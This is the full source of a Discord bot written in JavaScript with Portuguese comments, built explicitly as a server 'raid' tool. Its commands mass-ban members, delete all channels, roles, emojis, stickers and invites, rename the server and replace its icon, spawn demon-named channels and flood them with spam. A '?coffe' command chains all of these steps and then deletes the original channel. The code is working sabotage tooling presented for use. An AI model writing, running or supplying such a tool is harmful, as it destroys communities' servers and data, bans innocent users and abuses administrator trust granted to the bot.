require('dotenv').config();
const { Client, GatewayIntentBits, Partials, ChannelType } = require('discord.js');

const PREFIX = '?';
const FLOOD_DEFAULT = '🔥 RAID 🔥';
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// IDs que podem usar os comandos (deixe vazio pra liberar geral)
const RAIDERS = [];

const DEMONS = [
  'Lucifer', 'Belzebuth', 'Asmodeus', 'Leviathan', 'Satanas', 'Baphomet',
  'Abaddon', 'Mammon', 'Astaroth', 'Belial', 'Paimon', 'Moloch', 'Azazel',
  'Lilith', 'Zagan', 'Flauros', 'Andras', 'Baal', 'Dantalion', 'Stolas',
  'Amon', 'Buer', 'Gremory', 'Orobas', 'Sitri', 'Vassago', 'Samigina',
  'Marbas', 'Valefor', 'Aim', 'Naberius', 'Ronove', 'Berith', 'Astaroth',
  'Forneus', 'Foras', 'Gaap', 'Marchosias', 'Sabnock', 'Shax', 'Vine',
  'Bifrons', 'Vual', 'Halphas', 'Malphas', 'Raum', 'Focalor', 'Vepar',
];

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMembers,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.MessageContent,
  ],
  partials: [Partials.Channel, Partials.GuildMember],
});

let busy = false;

const pick = (arr, n) => {
  const c = [...arr];
  for (let i = c.length - 1; i > 0; i--) {
    const j = Math.floor(Math.random() * (i + 1));
    [c[i], c[j]] = [c[j], c[i]];
  }
  return c.slice(0, Math.min(n, c.length));
};

const nomeDemonio = () => pick(DEMONS, 1)[0];

function nomesDemonios(qtd) {
  const out = [];
  while (out.length < qtd) out.push(...pick(DEMONS, DEMONS.length));
  return out.slice(0, qtd);
}

const slug = (s) =>
  s.normalize('NFD').replace(/[\u0300-\u036f]/g, '')
    .toLowerCase().replace(/[^a-z0-9]+/g, '-').replace(/^-|-$/g, '');

client.once('ready', () => {
  console.log(`Logado como ${client.user.tag} | ${client.guilds.cache.size} servidores`);
});

client.on('messageCreate', async (msg) => {
  if (!msg.guild || msg.author.bot) return;
  if (!msg.content.startsWith(PREFIX)) return;

  const args = msg.content.slice(PREFIX.length).trim().split(/\s+/);
  const cmd = (args.shift() || '').toLowerCase();

  if (RAIDERS.length && !RAIDERS.includes(msg.author.id)) return;

  if (cmd === 'help' || cmd === 'ping') {
    return msg.reply('`?d` `?b` `?k` `?f` `?c` `?coffe`');
  }

  if (busy) return msg.reply('⏳ já tem uma raid rodando, espera acabar.');

  const guild = msg.guild;
  const me = guild.members.me;

  if (!me.permissions.has('Administrator')) {
    return msg.reply('me dá **Administrador** primeiro.');
  }

  busy = true;
  try {
    switch (cmd) {
      case 'd': {
        const sub = (args[0] || 'tudo').toLowerCase();
        if (sub === 'canais') await deleteChannels(guild, msg.channel.id);
        else if (sub === 'cargos') await deleteRoles(guild);
        else if (sub === 'emojis') await deleteEmojis(guild);
        else {
          await deleteChannels(guild, msg.channel.id);
          await deleteRoles(guild);
          await deleteEmojis(guild);
          await deleteInvites(guild);
        }
        await msg.channel.send('💀 servidor limpo.').catch(() => {});
        break;
      }

      case 'b': {
        const n = await banAll(guild);
        await msg.channel.send(`🔨 **${n}** membros banidos.`).catch(() => {});
        break;
      }

      case 'k': {
        await changeIdentity(guild, msg, args.join(' ') || nomeDemonio());
        await msg.channel.send('🖼️ identidade trocada.').catch(() => {});
        break;
      }

      case 'f': {
        const texto = args.join(' ') || FLOOD_DEFAULT;
        await flood(msg.channel, texto, 25);
        break;
      }

      case 'c': {
        const qtd = Math.min(parseInt(args[0]) || 10, 50);
        const criados = await criarCanais(guild, qtd);
        await msg.channel
          .send(`😈 **${criados.length}** canais demoníacos invocados.`)
          .catch(() => {});
        break;
      }

      case 'coffe': {
        await runCoffe(guild, msg, args);
        break;
      }
    }
  } catch (err) {
    console.error(err);
    await msg.channel.send(`❌ erro: \`${err.message}\``).catch(() => {});
  } finally {
    busy = false;
  }
});

/* ============ AÇÕES ============ */

async function criarCanais(guild, qtd = 10) {
  const nomes = nomesDemonios(qtd);

  const categoria = await guild.channels.create({
    name: `⛧ ${nomeDemonio()}`,
    type: ChannelType.GuildCategory,
  });

  const criados = [];

  for (const nome of nomes) {
    const ch = await guild.channels
      .create({ name: slug(nome), type: ChannelType.GuildText, parent: categoria.id })
      .catch(() => null);

    if (!ch) continue;

    criados.push({ canal: ch, nome });
    await ch.send(`**${nome}** despertou.`).catch(() => {});
    await sleep(300);
  }

  return criados;
}

async function floodDemonios(criados, vezes = 15) {
  for (const { canal, nome } of criados) {
    for (let i = 0; i < vezes; i++) {
      await canal.send(`**${nome}**`).catch(() => {});
    }
    await sleep(200);
  }
}

async function deleteChannels(guild, keepId) {
  for (const [, ch] of guild.channels.cache) {
    if (ch.id === keepId) continue;
    await ch.delete().catch(() => {});
    await sleep(120);
  }
}

async function deleteRoles(guild) {
  const me = guild.members.me;
  const roles = [...guild.roles.cache.values()]
    .filter((r) => r.id !== guild.id && !r.managed && r.position < me.roles.highest.position)
    .sort((a, b) => b.position - a.position);

  for (const r of roles) {
    await r.delete().catch(() => {});
    await sleep(180);
  }
}

async function deleteEmojis(guild) {
  for (const [, e] of guild.emojis.cache) {
    await e.delete().catch(() => {});
    await sleep(120);
  }
  await guild.stickers.fetch().catch(() => {});
  for (const [, s] of guild.stickers.cache) {
    await s.delete().catch(() => {});
    await sleep(120);
  }
}

async function deleteInvites(guild) {
  const invites = await guild.invites.fetch().catch(() => null);
  if (!invites) return;
  for (const [, inv] of invites) {
    await inv.delete().catch(() => {});
    await sleep(100);
  }
}

async function banAll(guild) {
  const me = guild.members.me;
  const all = await guild.members.fetch({ force: true });

  const alvos = all.filter(
    (m) =>
      m.id !== client.user.id &&
      m.bannable &&
      m.roles.highest.position < me.roles.highest.position
  );

  const lista = [...alvos.values()];

  for (let i = 0; i < lista.length; i += 5) {
    await Promise.all(
      lista.slice(i, i + 5).map((m) => m.ban({ reason: 'raid' }).catch(() => {}))
    );
    await sleep(900);
  }

  return lista.length;
}

async function toBuffer(url) {
  const res = await fetch(url);
  return Buffer.from(await res.arrayBuffer());
}

async function changeIdentity(guild, msg, nome) {
  const att = [...msg.attachments.values()];
  const patch = {};

  if (nome) patch.name = nome.slice(0, 100);
  if (att[0]) patch.icon = await toBuffer(att[0].url);
  if (att[1]) patch.banner = await toBuffer(att[1].url);

  if (!Object.keys(patch).length) throw new Error('manda nome e/ou anexos');
  await guild.edit(patch);
}

async function flood(channel, texto, vezes = 25) {
  for (let i = 0; i < vezes; i++) {
    await channel.send(texto).catch(() => {});
    await sleep(250);
  }
}

async function runCoffe(guild, msg, args) {
  const canalOriginal = msg.channel;
  const anexos = [...msg.attachments.values()];
  const texto = args.join(' ') || FLOOD_DEFAULT;
  const qtd = 12;

  await canalOriginal.send('☕ **?coffe** — etapa 1/6: banindo geral');
  await banAll(guild).catch(() => {});

  await canalOriginal.send('☕ etapa 2/6: invocando o nome').catch(() => {});
  const patch = { name: (args[0] || nomeDemonio()).slice(0, 100) };
  if (anexos[0]) patch.icon = await toBuffer(anexos[0].url).catch(() => null);
  if (anexos[1]) patch.banner = await toBuffer(anexos[1].url).catch(() => null);
  await guild.edit(patch).catch(() => {});

  await canalOriginal.send('☕ etapa 3/6: apagando canais').catch(() => {});
  await deleteChannels(guild, canalOriginal.id);

  await canalOriginal.send('☕ etapa 4/6: apagando cargos e emojis').catch(() => {});
  await deleteRoles(guild);
  await deleteEmojis(guild);
  await deleteInvites(guild);

  await canalOriginal.send('☕ etapa 5/6: abrindo o portal').catch(() => {});
  const criados = await criarCanais(guild, qtd);

  await canalOriginal.send('☕ etapa 6/6: possuindo os canais').catch(() => {});
  await floodDemonios(criados, 15);

  if (texto !== FLOOD_DEFAULT && criados[0]) {
    await flood(criados[0].canal, texto, 20);
  }

  await canalOriginal.delete().catch(() => {});
}

client.login(process.env.TOKEN);